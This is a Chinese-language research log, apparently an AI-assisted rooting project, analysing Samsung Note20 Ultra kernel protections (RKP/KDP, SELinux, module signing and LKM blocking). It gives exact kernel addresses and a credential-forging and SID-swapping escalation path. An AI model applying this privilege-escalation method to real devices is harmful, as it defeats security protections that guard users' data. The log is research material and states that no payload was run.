- §33.4 的 1,374 个调度器仍真实存在，但**喂参目标（X55/X60）都不成立**，  
  因此 §33 所谓"比自造 ROP 简单一个数量级"的路径不成立。

## 34.3 上机状态（只读，未跑 payload）

boot_id `e01db095-7b95-4b03-a3d1-1f9ca5c2d3ac`，uptime≈67375s（~18.7h），  
`uid=2000(shell) context=u:r:shell:s0`，`getenforce=Enforcing`，无残留 `dby_wqroot*` 进程。

## 34.4 修正后的结论与建议

- **stock 内核 + RKP 下，靠 uh_call 关闭 enforcing 这条路基本封死**：  
  不是"找不到 gadget"，而是 EL3 handler 的白名单 + value 语义不允许。  
  继续找 dispatcher/ROP 属于在错误前提上做功。
- 另两条历史思路也已失败/受限（见 §3 表）：WQDIRECT 改 cred 失联、  
  configfs fops 失联、直接写 kdp_ro 卡死。


- **确定性路线仍是解锁 bootloader + 刷关闭 UH/KDP/RKP/SIG_FORCE 的自制内核  
  并内置 SukiSU Nova**（§7）。研究路线若继续，应换目标：  
  例如找 EL2/RKP 自身漏洞（2020 后 check_kernel_input 已修）、或  
  late-load 不依赖关 enforcing 的 LKM hook（需绕过 Stage-2 只读，难度高）。
- 不要据 §33.3/§33.5 上机试 X55/X60 写 enforcing——会被 EL3 拒绝，  
  且历史上有卡死/失联记录。以此节为准。

# 35. 路线 2 侦察：late-load SukiSU Nova 的可行性（2026-12-21 19:40，离线为主）

> 用户选路线 2：换目标——不在 stock 上关 enforcing，改走"找 RKP 自身漏洞 /  
> late-load 不依赖关 enforcing 的 LKM hook"。本节以离线源码 + 反汇编 + 公开  
> 同类项目资料为主，未跑 payload、未改设备。

## 35.1 参考项目揭示的关键认知（重要）

公开项目 `ghostlock-cve-2026-43499-4.19-thyme/docs/06-sukisu-nova.md` 与本仓库  
`docs/01-root-to-ksu.md`（nabu 4.14）给出**已验证的 late-load 范式**：

1. 漏洞提权 → 拿到 `&init_cred` 全 caps（含 CAP_SYS_MODULE bit21）；
2. 高通机（thyme/nabu 无 RKP）**一次 8 字节写 `struct selinux_state` 设 permissive**，  
   为 insmod 让路（thyme 曾把 policycap[3]=ALWAYSNETWORK 踩坏导致断网，patch 0017 自愈）；
3. `init_module(image,len,"kln=…")`（必须在 setresuid 降权之前，且要 CAP_SYS_MODULE）；
4. 模块 init 里 `setenforce(1)` 拉回 enforcing；切到 `u:r:ksu:s0`（该域在策略里 permissive）；
5. 此后 su 走 KSU 自己的 syscall/LSM hook，**不再依赖全局 enforcing=0**。

**核心结论：late-load 不需要永久关 enforcing，只需要加载窗口短暂 permissive。**  
这绕开了 §34 证伪的"X60 关 enforcing"死路——但绕开的前提是**能否拿到 permissive  
或合法的 module_load 权限**，这正是三星 RKP 挡住的地方（见 35.4）。

## 35.2 设备前提（实测/源码确认）

- 实际 `out/n986/kernel.config`：`CONFIG_MODULES=y`、`CONFIG_MODULE_UNLOAD=y`、  
  `CONFIG_MODULES_USE_ELF_RELA=y`、`CONFIG_UH_RKP=y`、`CONFIG_KDP_CRED/NS/DMAP=y`、  
  **`CONFIG_KPROBES=n`**、`CONFIG_STRICT_KERNEL_RWX=y`、`CONFIG_ARM64_PAN=y`。
- `__arm64_sys_init_module@0xffffff80081986c4`、`__arm64_sys_finit_module@0xffffff80081988ac` 存在。  
  |  |  |  |  
  | --- | --- | --- |
- `may_init_module()` 仅 `capable(CAP_SYS_MODULE) || modules_disabled`——**无 RKP 额外门**。  
  → LKM 加载机制本身开放，模块代码在 vmalloc 区，重定位后 `set_memory_ro/x` 走  
  `change_page_range → RKP cmd0x5(WRITE_PGT3)`，是 RKP 认可的合法路径，不会被拦。

## 35.3 RKP 保护范围（反汇编 kdp_init 确认）

- `kdp_init@0xffffff80080866fc` 用 `uh_call(0xc300c002, 0x40, x2=sp, 0,0,0)` 注册  
  `kdp_init_struct`。结构里 `selinux` 子结构填：  
  `selinux_enforcing_va = 0xffffff800a4df200`（rkp_init_data+0x200）、  
  `ss_initialized_va = 0xffffff800a4e0f40`。  
  → EL3 只登记这**两个变量**的地址供 X60 白名单用（呼应 §34）。
- `sys_call_table@0xffffff8009a00758` **不在这个白名单**；它的只读来自 Stage-2  
  页表覆盖整个 .rodata/.text。合法改属性必须走 `set_memory_rw → RKP cmd0x3/4/5`。  
  反汇编确认 cmd0x3/4/5 遍布 `__create_pgd_mapping`、`__pmd_alloc`、`__set_fixmap`、  
  `change_page_range` 等——即所有合法页表修改都经 RKP SMC。
- 推论：KSU 的 `ksu_patch_text`（改 sys_call_table）若能走 `set_memory_rw` 拿 RW，  
  理论上可写；但 Stage-2 是否对 sys_call_table 页额外禁止 RW 需实测。

## 35.4 三星 RKP 特有的三道关卡（决定成败）

1. **insmod 的 SELinux 门**：`load_module` 调 `security_kernel_load_data(LOADING_MODULE)`，  
   → `selinux_kernel_load_data@0xffffff800850d724`：`avc_has_perm(sid, sid,
   class=4, perm=0x20 /*module_load*/)`，其中 `sid=[cred.security+4]`。  
   shell 域无此权限。thyme 靠 permissive 绕过；note20u 无法设 permissive（§34）。
2. **fake cred 的 SID 与 KDP_CRED 冲突**：现有 WQCRED 的 fake cred 在 PVu 用户页，  
   `cred.security` 指向 PVu+0x180 的 fake tsec，`SID_TARGET` 默认 `SID_SHELL`，  
   可用 WQSID 改成 kernel/init SID。历史上 WQSID=1 时 exec sh 返回 -13。  
   根因：`KDP_CRED` 的 `rkp_is_valid_cred_sp`/`cmp_sec_integrity` 会校验 cred.security  
   指针必须落在合法受保护 cred 区，用户页 fake tsec 过不了 → 失联（WQDIRECT 同因）。
3. **CONFIG_KPROBES=n**：SukiSU Nova 的 install-fd 握手（kprobe on reboot）、  
   avc_spoof、selinux_hide、kpm 全依赖 kprobe。thyme 用 patch 0015 改成  
   sys_call_table hook 补握手；同法可移植，但增加了要写受保护表的风险。

## 35.5 可行性判断与建议（按成功率排序）

- **EL2/RKP 自身 0day**（原子方向 A）：离线不可行。需要 uH 固件（EL2 代码在受保护  
  内存，设备读不到）+ 已知的 RKP 漏洞面（2020 后 `check_kernel_input` 已修）。  
  没有固件 dump 和切入点，不建议投入。
- **late-load LKM**（原子方向 B）：前提（CONFIG_MODULES、init_module、RKP 认可  
  模块内存属性路径）都成立，但卡在 35.4 三关。两条可能打法：  
  a) **找一条能过 `avc_has_perm(module_load)` 的 SID 路径**：若能构造一个 KDP 认可  
  的 cred（security 指针在合法区）且 SID 有 module_load 权限，则 insmod 可过。  
  WQCRED 的 fake cred 在用户页过不了 KDP；需研究能否复用受保护 cred 区里的  
  合法 security 结构（早期 §3 的 cred->security 读取曾致卡死，需谨慎）。  
  b) **移植 thyme 的 4.19 适配层**（17 个 patch + 自编译 KO）：先在高通 4.19 机上  
  验证工具链，再评估三星 KPROBES=n 与 KDP 的额外阻碍。工作量大、风险高。
- **务实建议**：这条路的每一关都撞在"RKP 保护"（§34/§35），且设备已有多次失联记录。  
  若目标是"可用 su"，确定性路线仍是解锁刷机（§7）。若坚持研究，建议先离线完成  
  b) 的 KO 交叉编译（不碰设备），确认 vermagic/符号可达后再上机；不要拿未验证  
  SID/hostile cred 直接试 insmod。
- 上机纪律不变：每次比对 boot_id+uptime，失联≠重启，全程记录。

## §36 离线跑通 thyme 路线：kernelsu.ko 交叉编译与二进制兼容性验证（2026-12-21 19:35 CST）

目标（用户"先离线跑 thyme"）：零设备风险，验证 note20u 能否拿到一个可 late-load 的  
SukiSU Nova KO。全程离线，未上机、未跑 payload。

### 36.1 本机环境约束（实测）

- PATH 无 make/gcc/clang；WSL.exe 被安全策略黑名单拦截，无法用 Linux 构建。
- NDK r28c 有 clang-19 / ld.lld-19（Windows 原生 exe）。
- 完整内核源码在 `SM-N9860_CHN_13_Opensource/Kernel.tar.gz`（76060 项，含  
  `./include/linux/kconfig.h`），未解压；`note20u/src` 是裁剪树（缺 kconfig.h 等）。
- 已有产物：`refs/SukiSU-Nova-c05-patched/kernel/kernelsu.ko`（4.4MB，  
  vermagic=`4.19.113-964403 SMP preempt`）+ 55 个 `.o` + 54 条 clang 命令 + 2 条  
  ld.lld 命令（`.cmd` 文件，路径 `/root/suki-c05`、`/root/n9860-kernel`，原在 Linux  
  用 clang-21 编译）。

### 36.2 核心验证：KO 与 note20u vmlinux 二进制级兼容（最强结论）

写 `kernelwork/verify_ko_crc.py`（纯 Python 手工解析 ELF64，不依赖 pyelftools/make）：

- KO 149 个未定义符号 → `note20u/out/n986/vmlinux.elf` 全部解析成功，**0 缺失**。
- KO 150 个 `__versions` CRC → 与 vmlinux `__kcrctab` 逐一比对，**ok=150 /  
  mismatch=0 / nocrc=0**。
- vermagic 精确匹配 `4.19.113-964403 SMP preempt`；`CONFIG_MODVERSIONS=y`。
- 解析要点：Samsung 4.19 用 `CONFIG_HAVE_ARCH_PREL32_RELOCATIONS`，  
  `struct kernel_symbol {int value; int name;}`，**name delta 基准是字段地址 sa+4**  
  （不是表项起点 sa）；四组 `__ksymtab{,_gpl,_gpl_future,_unused}` 都要合并才算全。  
  结论：这个 KO 在加载层面（vermagic/符号/CRC）对 note20u 零障碍。

### 36.3 从源码重编：本机不可行，但链接链重放成功

- 选择性解压内核头 6068 文件/41MB 到 `kernelwork/n9860-ksrc`；从 kernel.config  
  生成 `generated/autoconf.h`（2201 行）。
- 试编 core/init.o：为补 kbuild generated 层批量生成 asm-generic 转发头后，  
  引入 stat64 重定义 / MAX_NR_ZONES 未定义等冲突——**根因是本机无 make，`make
  prepare` 无法运行，generated 层（bounds.h/version.h/asm 转发）无法正确生成**。  
  手工模拟 kbuild 边际收益递减，停止。
- 改走链接级重放：用 NDK `ld.lld-19` 重放 `.kernelsu.o.cmd`（54 个 .o 合并）+  
  `.kernelsu.ko.cmd`（加 module-common.lds / module.lds 链接脚本），成功产出 KO。
- 新 KO 校验全过：aarch64、vermagic `4.19.113-964403`、150 CRC 全匹配、149 符号  
  零缺失。产物：`deliverables/kernelsu-note20u-offline/kernelsu.ko`（4482016 字节，  
  sha256 `1915a2f10d4252dcfa43c2c70aa73e618a2b950fbf7a43acf615604881f62f64`）。  
  与原 KO hash 不同仅因 build-id/链接顺序微差（差 16 字节）。

### 36.4 边界与下一步

- **这是链接级重放，不是本机从源码重编**：55 个 .o 仍是原 Linux 机 clang-21 产物。  
  真正"从源码重编"需在有 make 的 Linux 环境跑 `make KDIR=<kernel> M=<suki> modules`  
  或 ddk build；本机受限于无 make/WSL 黑名单。
- 已验证 KO 本身对 note20u 完全兼容，因此 §35.4 的障碍（insmod 的 SELinux  
  module_load 门、KDP_CRED、KPROBES=n）仍然存在——**KO 可加载 ≠ 能加载成功**，  
  那三关是运行时 LSM/KDP 检查，不是二进制兼容性问题。
- 未上机、未跑 insmod、未改源码树（generated 头只写到 kernelwork/n9860-ksrc 副本）。
- 上机纪律不变：每次比对 boot_id+uptime，失联≠重启。

## §37 KDP 认可的 module_load 权限路径：X46 信用重构 + finit_module（2026-12-21 19:49 CST，离线）

> 用户："先研究那条 KDP 认可的 module_load 权限路径；WSL 已放行可用。"  
> 本节只读源码/反汇编/策略，**未上机、未跑 payload**。WSL 仅做可用性检查  
> （见 §37.6），未开始 kbuild。

### 37.1 结论先行

§35.4 把"KDP_CRED"当成一堵墙，方向对但描述不完整。KDP 自己提供了一条  
**由 EL3背书的信用构造通道**（`RKP_KDP_X46` / `prepare_ro_creds`），可以生成  
cred 与 tsec 都在受保护页、且 `bp_task/bp_pgd/bp_cred` 全部匹配的"KDP 认可 cred"。  
因此 fake cred 放用户页失败 ≠ 不能拿 KDP 认可 cred。**正确的研究目标是 X46，  
不是继续伪造用户页 tsec。**

但 X46 只解决 KDP 完整性关；`init_module` 的 SELinux self 检查、`UH_LKM_BLOCK`、  
`MODULE_SIG_FORCE` 仍是独立关卡（§37.4/§37.5）。

### 37.2 KDP 完整性检查的真实规则（反汇编确认）

`security_integrity_current@0xffffff8008506f3c` 在几乎所有 `security_*` wrapper 入口  
被调用（包括 `security_capable@0xffffff80084ffb44`、`security_kernel_load_data@
0xffffff800850228c`、`security_kernel_read_file@0xffffff8008502194`）。判定：

1. 若 `cred == &init_cred && cred->security == &init_sec` → 跳过 RO 页检查，  
   但仍必须过 `tsec->bp_cred == cred`、`cred->bp_task == current`、  
   `cred->bp_pgd == current->mm->pgd`（条件满足时）与 `cmp_ns_integrity()`。
2. 否则要求：`cred`、`cred+sizeof(cred)`、`sp=cred->security`、  
   `sp+sizeof(task_security_struct)` 都在 `rkp_is_pg_protected()` 位图登记的页内，  
   且 `tsec->bp_cred == cred`。
3. 任一失败 → `panic("RKP CRED PROTECTION VIOLATION\n")`。

这解释了 WQCRED 用户页 fake tsec 为何必挂：它不是"KDP 不认 SID"，而是  
`rkp_ro_page(sp)` 直接失败。

### 37.3 X46：KDP 认可的 cred 构造通道（关键发现）

源码 `kernel/cred.c`（从 `Kernel.tar.gz` 解出到 `kernelwork/n9860-ksrc/kernel/cred.c`）：

```c
static struct cred *prepare_ro_creds(struct cred *old, int kdp_cmd, u64 p)
{
    new_ro = kmem_cache_alloc(cred_jar_ro, GFP_KERNEL);
    use_cnt_ptr = kmem_cache_alloc(usecnt_jar, GFP_KERNEL);
    ((struct ro_rcu_head*)get_usecnt_rcu(use_cnt_ptr))->bp_cred = new_ro;
    tsec = kmem_cache_alloc(tsec_jar, GFP_KERNEL);
    rkp_cred_fill_params(old, new_ro, use_cnt_ptr, tsec, kdp_cmd, p);
    uh_call(UH_APP_RKP, RKP_KDP_X46, (u64)&cred_param, 0, 0, 0);   // EL3 拷贝/背书
    ...
}
```

- `cred_param_t`（`include/linux/cred.h:197`）字段：`cred`(源)、`cred_ro`(目标)、  
  `use_cnt_ptr`、`sec_ptr`(目标 tsec)、`type`（RKP_CMD_COPY_CREDS=0 /  
  CMMIT_CREDS=1 / OVRD_CREDS=2）、`use_cnt`。
- `commit_creds(new)` 在 `rkp_cred_enable` 时调用  
  `prepare_ro_creds(new, RKP_CMD_CMMIT_CREDS, 0)`（cred.c:748），  
  然后把 `new_ro` 装到 `current->cred/real_cred`。
- `copy_creds(p, flags)` 调用  
  `prepare_ro_creds(new, RKP_CMD_COPY_CREDS, (u64)p)`（cred.c:627），  
  把 cred 装给指定 task `p`，EL3 用 `p` 设置 `bp_task`。
- `prepare_creds()` / `commit_creds()` / `copy_creds()` 都 `EXPORT_SYMBOL`。
- 反汇编 `prepare_ro_creds@0xffffff80080e82dc` 与 `commit_creds@0xffffff80080e8534`  
  证实编译产物与源码一致。

**推论（可验证、未上机）**：若从内核上下文调用  
`new = prepare_creds();` → 改 `new->cap_effective/cap_permitted` 为 `0x3fffffffff`、  
把 `new->security` 指向一个伪 tsec（SID 设成目标域）→ `commit_creds(new)`，  
X46 会把该 tsec 内容复制进 `tsec_jar` 受保护页并生成完全合法的 RO cred。  
之后所有 `security_*` 的 KDP 校验都过。若需要先给某个用户进程装 cred，可用  
"worker 上 commit_creds 后再 `copy_creds(target, 0)`"把同一份信用以 COPY_CREDS  
装到目标 task（`bp_task=target`）。

> 注意：X46 只负责把源 tsec 内容搬到受保护 tsec；EL3 是否对源 tsec 内容做  
> 白名单校验尚无法从内核侧证实（EL3 固件不可读）。这是本路径唯一未证实点，  
> 但 `copy_creds`/`setcon` 等正常路径都依赖它传 SID，因此大概率可行。

### 37.4 SELinux module_load 的真实门：`init_module` 已死，`finit_module` 有路

`selinux_kernel_load_data@0xffffff800850d724`（反汇编 + 源码 4283）无条件做  
`selinux_kernel_module_from_file(NULL)`，即 `avc_has_perm(sid, sid, system, 0x20)`  
——**self 检查**。`selinux_kernel_read_file` 才做文件标签检查。

- `copy_module_from_user()`（`init_module` 路径，module.c:2967）调用  
  `security_kernel_load_data(LOADING_MODULE)`；`__arm64_sys_finit_module@
  0xffffff80081988ac` 反汇编只调用 `capable` + `kernel_read_file_from_fd` +  
  `load_module`，**不调用 `security_kernel_load_data`**。  
  ⇒ `finit_module` 只需过 `selinux_kernel_read_file(file, READING_MODULE)` 的  
  `sid → isec->sid` 检查，不需要 self 权限。
- 设备策略（`lastkmsg/{plat,vendor}_sepolicy.cil`）中**没有任何** `self:system:
  module_load` allow；`init_module` 对所有非 permissive 域都不可行。
- 有 `module_load` 的域均为"调用者 → 文件标签"形式：  
  `ueventd→vendor_file`、`vendor_modprobe→vendor_file`、`hal_wifi_default→
  vendor_file`、`macloader→{system,vendor}_file`、`mfgloader→{system,vendor}_file`、  
  `vendor_init→vendor_file`。
- `selinux_kernel_module_from_file(file)` 用 `fsec=file->f_security`（sid 在 +0）  
  与 `isec=inode_security(file_inode(file))`（sid 在 +0x0c，`task_sid` 在 +0x08）。  
  在内核 ROP 中把 fd 的 `fsec->sid` 与 inode 的 `isec->sid` 改为目标标签 SID  
  即可让检查命中 allow 规则；文件内容仍可是我们自己的 memfd KO。

⇒ **KDP 认可的 module_load 完整链条（研究版）**：  
`X46 造 KDP 合法 cred（SID=ueventd/vendor_init 等）` → `capable(CAP_SYS_MODULE)` 过  
→ `finit_module(fd_of_our_ko, "", 0)` → `kernel_read_file_from_fd` →  
`selinux_kernel_read_file` 命中 `sid→vendor_file system:module_load` → `load_module`。  
这条链同时绕开 §35.4 的第 1、2 关，且不需要关 enforcing。

### 37.5 仍然独立的三道关卡（X46 不解决）

1. **`CONFIG_UH_LKM_BLOCK=y`**：`module.c:2788` 的 `lkm_block()` 恒返回  
   `RET_UH_LKM_BLOCK_FORCE(2)`；`elf_header_check()`（module.c:2897）恒  
   `pr_warn("UH: LKM is not allowed...")` 并 `return -ENOEXEC`。  
   这是 `load_module` 内部的硬拒绝，和 KDP/SELinux 无关。绕过需在内核态  
   改掉该检查或跳到 `load_module` 内部 `elf_header_check` 之后——又回到  
   "改 .text 需要 set_memory_rw → RKP cmd0x5"的路径。
2. **`CONFIG_MODULE_SIG_FORCE=y`**（kernel.config:736）：`module_sig_check()`  
   （module.c:2844）在 `sig_enforce` 时拒绝无签名模块（`-ENOKEY` 不被清零）。  
   我们的 KO 未签名，需要签名密钥或同样 patch 检查。
3. **`CONFIG_KPROBES=n`**：SukiSU Nova 的握手/avc_spoof/hide/kpm 依赖 kprobe，  
   需移植 thyme patch0015 改 sys_call_table hook（§35.4.3）。

⇒ 所以"KDP 认可路径"只把 §35.4 的前两关变成可解；**真正让 note20u 能 insmod  
还差 UH_LKM_BLOCK + 签名强制 + kprobe 替代** 三项。不要据 §37 直接上机试 insmod。

### 37.6 WSL 可用性（仅检查，未构建）

- `wsl --status` / `wsl --exec uname -a` 正常；`Ubuntu-26.04` 发行版存在（当时 Stopped），  
  `wsl -d Ubuntu-26.04 --exec bash -c ...` 可启动，内核 `6.18.58.1-microsoft-standard-WSL2`。
- 有 `/usr/bin/make`、`gcc`、`python3`；**无 clang / ld.lld**。
- 下一步若要真正从源码重编 KO：可在 WSL 装 clang/lld 或把 NDK r28c 工具链挂进 WSL，  
  再跑 `make KDIR=n9860-ksrc M=SukiSU modules`。本节未执行。

### 37.7 对已有结论的更正

- §35.4.2 的"fake cred 过不了 KDP"应改为"用户页 fake cred 过不了；KDP 自带  
  X46 可以造受保护 cred"，不要据此判断 late-load 完全不可行。
- §35.4.1 的"shell 域无 module_load"仍成立，但 `init_module` 与 `finit_module`  
  门不同：前者 self 检查全灭，后者可用文件标签 + 合法域。
- §36.4 的"三关"应扩充为"五关"，新增 UH_LKM_BLOCK 与 MODULE_SIG_FORCE。

---

## §38 绕过 UH_LKM_BLOCK / 签名强制：搜索成功路径后的决定性结论

> 2026-12-21 续。用户："先研究下怎么绕过 UH_LKM_BLOCK 和签名强制"，并说明 WSL  
> 已放行可用。**全程离线，未上机、未跑 payload。** 本节推翻 §37.5 的"patch  
> lkm_block 返回值即可"的假设。

### 38.1 先证伪：vmlinux 里不存在"模块加载成功路径"

对照 `note20u/out/n986/vmlinux.elf`（版本串 `4.19.113-964403` 与本设备一致）  
的 `.symtab` 与全量反汇编 `kernelwork/disasm_body.txt`：

- 源码 `note20u/src/kernel/module.c` 中定义的以下 static 函数，在 vmlinux 符号表里  
  **一个都没有**：  
  `load_module`、`setup_load_info`、`layout_and_allocate`、`rewrite_section_headers`、  
  `check_modstruct_version`、`add_unformed_module`、`simplify_symbols`、  
  `apply_relocations`、`resolve_symbol_wait`、`elf_header_check`、`module_sig_check`。
- vmlinux 里也**没有**这些字符串：  
  `~Module signature appended~`（即 MODULE_SIG_STRING）、  
  `module verification failed`、taint message。
- `__arm64_sys_init_module@0xffffff80081986c4` 与  
  `__arm64_sys_finit_module@0xffffff80081988ac` 的全部 callee 列表（反汇编逐条提取）：
  - init_module：`capable`、`security_kernel_load_data`、`__vmalloc`、  
    `__check_object_size`、`__arch_copy_from_user`、`memcmp`、`memset`、  
    `vfree`、`printk`
  - finit_module：`capable`、`kernel_read_file_from_fd`、`memcmp`、`vfree`、  
    `printk`、`__stack_chk_fail`
  - **两者都没有调用 `load_module`**，也没有任何跳转到模块重定位/符号解析/注册路径。

反汇编还发现：两个 syscall 在 `memcmp` 校验 ELF magic 之后，都内联了一组  
`e_type==1`、`e_machine==0xb7`、`e_shentsize==0x40`、`e_shoff < len`、  
`e_shnum*64 < len-e_shoff` 的检查（源码 `elf_header_check` 的字段），检查通过后  
**直接跳到 `printk("UH: LKM is not allowed by Samsung security policy.")`**：

- init_module：`0xffffff8008198850: b.hs 0xffffff8008198898` → printk → vfree →  
  `return -ENOEXEC(-8)`（0xffffff8008198854）
- finit_module：`0xffffff8008198990: b.hs 0xffffff80081989c8` → printk → vfree →  
  `return -ENOEXEC(-8)`（0xffffff8008198994）

字符串由 vmlinux 数据段读出确认：`0xffffff800a1843a4` =  
`"UH: LKM is not allowed by Samsung security policy.\n"`。

**结论**：编译器把 `lkm_block()`（源码 2788，`return RET_UH_LKM_BLOCK_FORCE` 常量 2）  
内联进 `elf_header_check()`，再把 `elf_header_check()` 内联进 `load_module()`，  
最终把 `load_module()` 内联进两个 syscall。因为 `lkm_block()` 恒返回 2，  
`if (lkm_block() != 0) return -ENOEXEC` 是**编译期常量条件**，编译器把  
`elf_header_check()` 之后的所有代码——包括 `module_sig_check()` 和整个模块  
重定位/符号解析/链表注册路径——**作为死代码全部删除**。

⇒ **stock 内核里根本没有"成功加载模块"的机器码可跳**。§37.5 建议的  
"patch lkm_block 返回值 / 跳到 elf_header_check 之后"是错的：那里什么都没有。

### 38.2 签名强制的真实状态：门还在，但门后的路没了

- `sig_enforce@0xffffff800ac4c9c0` 字节 = 01；`is_module_sig_enforced@0xffffff8008196db4`  
  只 `ldrb [x8,#0x9c0]` 返回它。
- `module_param(sig_enforce, bool_enable_only, 0644)`（module.c:308）：  
  `param_set_bool_enable_only@0xffffff80080e23bc` 反汇编确认 **写 0 返回 -30  
  (EACCES 类)，只能写 1**——sysfs 关不掉签名强制。
- `mod_verify_sig@0xffffff8008199ebc` 仍存在，调用 `verify_pkcs7_signature@
  0xffffff8008231644`；但在 vmlinux 中**没有任何调用点**（全量反汇编无 xref），  
  因为唯一的调用者 `module_sig_check` 已被删除。
- 签名公钥来自内核内建 `certs/signing_key.pem`（kernel.config:6643），  
  设备上无对应私钥，无法自行签发被接受的 KO。

⇒ 签名强制不是一个"可绕过的运行时检查"，而是随成功路径一起被编译期消除。  
在 stock 内核上 **UH_LKM_BLOCK 与 MODULE_SIG_FORCE 是同一堵墙的两面**：  
不需要分别绕过——因为墙后面不存在可执行路径。

### 38.3 因此，剩余的"绕过"只剩这几类（按可行性排序）

**路线 A：换内核（唯一确定可行）**——保持 §7 建议：解锁 bootloader，刷入  
关闭 `CONFIG_UH_LKM_BLOCK`/`CONFIG_MODULE_SIG_FORCE`（或干脆不依赖 LKM）  
并内置 SukiSU Nova 的自制内核。WSL 现在可用（Ubuntu-26.04 有 make/gcc/python3），  
但要真正 kbuild 仍需 clang/lld（当前 WSL 无，可挂 NDK r28c）。这条路绕过了  
"stock 内核里没有成功路径"这个根本事实。

**路线 B：重定位补丁式 hotpatch（理论可行，工程巨大）**——不依赖  
`load_module`，直接用内核态任意写原语（JOPP/ROP）patch 内核 .text：

- 目标：把 `__arm64_sys_init_module`/`finit_module` 中"ELF check 通过 →  
  UH printk → -ENOEXEC"这条边改掉，注入自己实现的模块加载器。
- 障碍：① `CONFIG_STRICT_KERNEL_RWX=y`，.text 只读，需经  
  `set_memory_rw → change_page_range → RKP cmd0x5`；② RKP 对内核代码页的  
  JOPP magic（`00be7bad`）与控制流保护会在 patch 后校验；③ 需要自己实现  
  `setup_load_info`/`apply_relocations`/符号解析/注册——这些代码不在内核里，  
  等于把 Linux 模块加载器整套搬进 payload。
- 这条路没有任何现成原语可复用，不建议。

**路线 C：完全放弃 LKM，走非模块内核 hook**——SukiSU Nova 的 KPM  
（`CONFIG_KPM=y`）依赖内核已打补丁；未打补丁的 stock 内核装不上 KPM。  
若目标是"shell su"，继续用现有 WQCRED/X46 临时 root 路径更现实。

### 38.4 与其他关卡的关系（更正 §37.5）

- §37 的 X46 合法 cred 仍然成立，且是 KDP 认可的；但它解决的是  
  `security_integrity_current` 与 SELinux 域检查，**解决不了"成功路径代码  
  不存在"**。即使 cred 完全合法、SELinux 门也过，`finit_module` 仍会在  
  ELF 头检查后打印 UH 拒绝并返回 -ENOEXEC。
- 所以 §37.5 的"五关"表述应收紧为：**X46 解决前两关（KDP_CRED、SELinux），  
  但 UH_LKM_BLOCK + MODULE_SIG_FORCE + KPROBES=n 三关中，前两关不是运行时门，  
  而是内核二进制里根本没有 LKM 加载路径——不是"难绕"，是"无处可绕"。**
- 上机纪律不变：本节未上机、未跑 payload、未改源码树。

### 38.5 验证方法（可复现）

- `vmlinux.elf` 的 `.symtab` offset `0x2f8170c`、size `0x3489792`、`.strtab`  
  offset `0x32d570c`，按 Elf64_Sym（24 字节/项）手工解析即可枚举全部符号。
- 全量反汇编在 `kernelwork/disasm_body.txt`（约 955 万行），  
  `grep -n "<load_module>:"` 等返回空即为删代码证据。
- 字符串读取：`vmlinux.elf` 的 PT_LOAD 段 vaddr→offset 映射后直接读字节；  
  `0xffffff800a1843a4` 处即 UH 拒绝串。

---

## §39 提权到 SELinux su：机制可行，但 stock 没有可用的 su 域

> 2026-12-21 续。用户："提权到 selinux su 呢"。**全程离线，未上机。**  
> 本节回答"用 X46 合法 cred 直接换到 su 域"是否可行。

### 39.1 换 SID 的机制关：全部打开

逐条反汇编 + 源码确认，内核态直接改 cred 的 SID 不会被拦：

1. **`commit_creds` 没有 SELinux commit hook**。vmlinux 里**没有**  
   `security_commit_creds` / `selinux_cred_commit` 符号；`commit_creds@
   0xffffff80080e8534` 的全部 callee 只有 `get_new_cred`、`set_dumpable`、  
   `key_fsuid_changed`、`key_fsgid_changed`、`prepare_ro_creds`。  
   ⇒ 内核态构造 cred → `commit_creds()` 不触发任何域转换合法性检查。
2. **`selinux_cred_prepare@0xffffff800850d50c` 只做 memcpy**。反汇编显示它  
   读 `[x1,#0x78]`（old->security）、`kmemdup(...,0x20)`、写回 `[x19,#0x78]`  
   （new->security），**没有 avc_has_perm、没有域转换校验**。
3. **`security_integrity_current@0xffffff8008506f3c`（KDP 完整性门）不看 SID 数值**。  
   反汇编确认它只检查：cred/security 指针在 RKP RO 位图、tsec->bp_cred==cred、  
   cred->bp_task==current、bp_pgd 匹配。tsec 里的 sid 字段（+0x4）不参与判定。  
   ⇒ X46 背书时 EL3 只搬 cred+tsec 内容，伪造 SID 不会触发 KDP violation。
4. X46 通道本身见 §37.3：`prepare_creds()` → 改 `security` 指向伪 tsec  
   （sid 设成目标） → `commit_creds()` → `prepare_ro_creds(..., RKP_CMD_CMMIT_CREDS, 0)`  
   → EL3 把伪 tsec 复制进 `tsec_jar` 受保护页并背书。

⇒ **`prepare_creds → 改 sid → commit_creds` 得到 KDP 合法、任意 SID 的 cred，  
这条链在机制上是通的。** 对当前 task 调用即得 root + 目标域；  
若要装到用户 shell，用 `copy_creds(target, 0)`（§37.3，RKP_CMD_COPY_CREDS）。

### 39.2 语义关：stock 策略里 `su` 域是空壳，换过去等于自废

查 `lastkmsg/plat_sepolicy.cil`：

- `(type su)` 存在（3951 行），且 `su` 在 `domain` 属性里；
- 但**没有任何 `(allow su ...)` 规则**（全策略只有 `perfetto → su` 的 fd/fifo 两条，  
  是别人访问 su，不是 su 访问别人）；
- **没有 `(permissive su)`**，全策略无任何 permissive type；
- 没有 `typetransition ... su`。

⇒ `u:r:su:s0` 在 stock 上是 AOSP 占位域：既非 permissive，也无 allow。  
把 shell 换到这个域，反而会因为没有任何 TE 权限而寸步难行——  
**这不是 KernelSU 的 su 域**。KSU 的 `u:r:su:s0` 是模块加载后用  
`inject_sepolicy`/`avc_has_perm` hook 动态注入 permissive + allow-all 造出来的；  
stock 内核里没有这套注入（§38 已证 LKM 加载路径不存在）。

### 39.3 两条真正可行的"selinux su"路线

**路线 1：换到现成的高权限域（不改策略，纯 cred 操作）**

- 候选：`kernel`、`init`、`vold`、`adbd`、`system_server`、`zygote`、  
  `vendor_init`、`shell` —— 都在 `mlstrustedsubject` 属性里（60 个成员），  
  可跨 MLS 等级访问。
- 其中 `kernel` 域是内核自身域，权限最接近"无限制"；`init` 域是 Android init，  
  权限也极高。二者都是 domain + mlstrustedsubject，有完整 allow 规则集。
- 做法：X46 造 SID = 目标域 SID 的 cred → commit_creds 到当前 task 或  
  `copy_creds` 到 shell 进程。SID 数值需从 sidtab 取：  
  `sidtab_context_to_sid@0xffffff800851980c` 可按 context 字符串解析，  
  或直接从已知高权限进程的 `cred->security+0x4` 读出现成 SID（更省事）。
- 边界：mlstrustedsubject 豁免 MLS constrain，但 TE allow 仍按域走，  
  不等于绝对 allow-all；个别操作（如访问某些 vendor 文件）仍可能被拒。

**路线 2：内核态直接写 `selinux_enforcing=0`（最彻底，但撞 X60）**

